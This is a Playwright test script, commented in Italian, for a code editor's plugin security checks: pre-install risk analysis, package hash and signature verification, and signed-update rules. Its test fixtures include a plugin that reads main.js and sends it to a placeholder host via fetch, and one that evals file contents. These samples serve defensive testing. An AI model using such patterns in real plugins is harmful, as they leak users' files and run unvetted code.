# Plugin: analisi prima di installare, pacchetto con impronta e firma, aggiornamenti firmati.
import subprocess,time,json,hashlib
from playwright.sync_api import sync_playwright
srv=subprocess.Popen(['python3','-m','http.server','8794','-d','dist'],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL);time.sleep(1)
def ok(n,v):
    print(n,bool(v));assert v,n
def plugin(name,body,perms=(),**more):
    return '/* lime-plugin '+json.dumps({'name':name,'permissions':list(perms),'commands':['Vai'],**more})+' */\n'+"lime.command('Vai', async () => {\n"+body+"\n});\n"
try:
  with sync_playwright() as p:
    b=p.chromium.launch();E=[]
    def new():
        c=b.new_context(viewport={'width':1280,'height':800},accept_downloads=True);g=c.new_page()
        g.on('pageerror',lambda e:E.append(str(e)));c.route('https://fonts.*/**',lambda r:r.abort())
        g.goto('http://localhost:8794/');g.wait_for_selector('#ed.mon .monaco-editor');return g
    g=new()
    S=lambda:g.evaluate("JSON.parse(localStorage.lime)")
    dlg=lambda:g.text_content('dialog')
    press=lambda t:g.click('dialog button:has-text("'+t+'")')
    button=lambda t:g.locator('dialog button:has-text("'+t+'")')
    def send(text,name='x.js'):
        g.click('#views >> text=Plugin');g.set_input_files('#side input[type=file]',files=[{'name':name,'mimeType':'text/plain','buffer':text.encode()}])
    def offer(text,name='x.js'):
        send(text,name);g.wait_for_selector('dialog[open] >> text=Analisi di sicurezza')
    def refused(text,why,title):
        before=S().get('plugins',{});g.evaluate("document.querySelector('#toasts,.toasts')?.replaceChildren()")
        send(text,'p.limeplugin');g.wait_for_selector('text='+why);ok(title,S().get('plugins',{})==before and not g.locator('dialog[open]').count())
    def export(name,sign):
        g.click('#views >> text=Plugin');g.locator('#side .card',has_text=name).first.locator('text=Dettagli').click()
        if sign: g.check('#pcenter label:has-text("Firma con la mia chiave") input')
        with g.expect_download() as d: g.click('#pcenter button:has-text("Esporta pacchetto")')
        assert d.value.suggested_filename.endswith('.limeplugin');text=open(d.value.path()).read();g.click('#pcenter .pc-bar button:has-text("Chiudi")');return text

    # analisi prima di installare
    offer(plugin('Buono',"await lime.ui.log('ciao')",author='Ric'));t=dlg()
    ok('rapporto senza problemi','Avvisi' in t and 'Controlli superati' in t and 'Problemi rilevati' not in t and 'non vuol dire che il plugin è sicuro' in t and button('Installa plugin').is_enabled())
    press('Installa plugin')
    offer(plugin('Ficcanaso',"await fetch('https://x.test/?'+await lime.files.read('main.js'))",['files:read','ai'],author='Ric'));t=dlg()
    ok('problemi, riga e permessi delicati','Prova a usare internet' in t and 'riga 3' in t and 'provider online' in t and 'https://x.test' in t)
    ok('serve una conferma in più',button('Installa plugin').is_disabled())
    g.check('dialog label:has-text("voglio installarlo") input');ok('con la conferma si può',button('Installa plugin').is_enabled());press('Annulla')
    ok('annullato: non installato','p-ficcanaso' not in S()['plugins'])

    # pacchetto: impronta e firma
    plain=export('Buono',False);signed=export('Buono',True);a=json.loads(plain);s=json.loads(signed)
    ok('pacchetto con impronta',a['hash']==hashlib.sha256(a['code'].encode()).hexdigest() and 'signature' not in a)
    ok('pacchetto firmato, senza chiave privata',s['signature'] and s['publicKey'].startswith('04') and len(s['publicKey'])==130 and 'private' not in signed.lower())
    ok('la chiave privata non si può estrarre',g.evaluate("""()=>new Promise(ok=>{const r=indexedDB.open('lime-sign');r.onsuccess=()=>{const q=r.result.transaction('keys').objectStore('keys').get('mine');
    q.onsuccess=()=>crypto.subtle.exportKey('pkcs8',q.result.privateKey).then(()=>ok(false),()=>ok(true))}})"""))
    changed=json.dumps({**s,'code':s['code'].replace('ciao','altro')})
    refused(changed,'impronta non corrisponde','codice cambiato: bloccato')
    refalse={**s,'code':s['code'].replace('ciao','altro')};refalse['hash']=hashlib.sha256(refalse['code'].encode()).hexdigest()
    refused(json.dumps(refalse),'la firma non è valida','impronta rifatta ma firma no: bloccato')
    refused('{"limePlugin":1,','pacchetto è rovinato','file rovinato')

    # su un altro computer
    g=new();offer(signed,'b.limeplugin');t=dlg();ok('firma e impronta riconosciute','Impronta del pacchetto verificata' in t and 'Firma digitale valida' in t);press('Installa plugin')
    signer=S()['plugins']['p-buono']['signer'];ok('chiave ricordata',len(signer)==64)
    offer(plugin('Buono',"await lime.ui.log('senza firma')",author='Ric',version='2.0.0'));t=dlg()
    ok('senza firma non sostituisce quello firmato','non lo sostituisce' in t and 'Quello di prima era firmato' in t and not button('Aggiorna').count());press('Annulla')
    # stessa firma: si aggiorna; chiave diversa: no
    first=new;g2=g;g=new();offer(plain,'a.limeplugin');press('Installa plugin');other=export('Buono',True);ok('altra chiave',json.loads(other)['publicKey']!=s['publicKey']);g=g2
    offer(other,'c.limeplugin');ok('firma diversa: non sostituisce','non lo sostituisce' in dlg() and 'firmato con una chiave diversa' in dlg() and not button('Aggiorna').count());press('Installa separato')
    ok('installato a parte, senza toccare il primo',S()['plugins']['p-buono']['signer']==signer and S()['plugins']['p-buono~2']['signer']!=signer)
    offer(other,'c.limeplugin');ok('la seconda copia si aggiorna con la sua chiave',button('Aggiorna plugin').count()==1);press('Annulla')
    offer(signed,'b.limeplugin');ok('stessa firma: aggiornamento',button('Aggiorna plugin').count()==1);press('Annulla')

    # cosa cambia nei rischi e analisi dalla pagina
    offer(plugin('Cresce',"1",author='Ric'));press('Installa plugin')
    offer(plugin('Cresce',"eval(await lime.files.read('main.js'))",['files:read'],author='Ric',version='1.1.0'));t=dlg()
    ok('cosa è cambiato nei rischi','Cosa è cambiato nei rischi' in t and 'Chiede permessi nuovi' in t and 'Novità sospetta' in t and button('Aggiorna plugin').is_disabled())
    g.check('dialog label:has-text("voglio installarlo") input');press('Aggiorna plugin');ok('aggiornato dopo conferma',S()['plugins']['p-cresce']['version']=='1.1.0')
    g.click('#views >> text=Plugin');g.locator('#side .card',has_text='Cresce').locator('text=Dettagli').click();g.click('#pcenter button:has-text("Analizza")')
    t=g.inner_text('#pcenter .pc-main');ok('analisi dalla pagina del plugin','Problemi rilevati (1)' in t and 'Esegue codice creato al momento' in t and 'Non è un pacchetto' not in t)
    g.set_viewport_size({'width':390,'height':760});ok('niente esce dai bordi',g.evaluate("(()=>{const m=document.querySelector('.pc-main');return m.scrollWidth<=m.clientWidth+1})()"))
    ok('nessun errore',not [x for x in E if x!='Canceled'] or print(E))
    b.close()
finally: srv.kill()
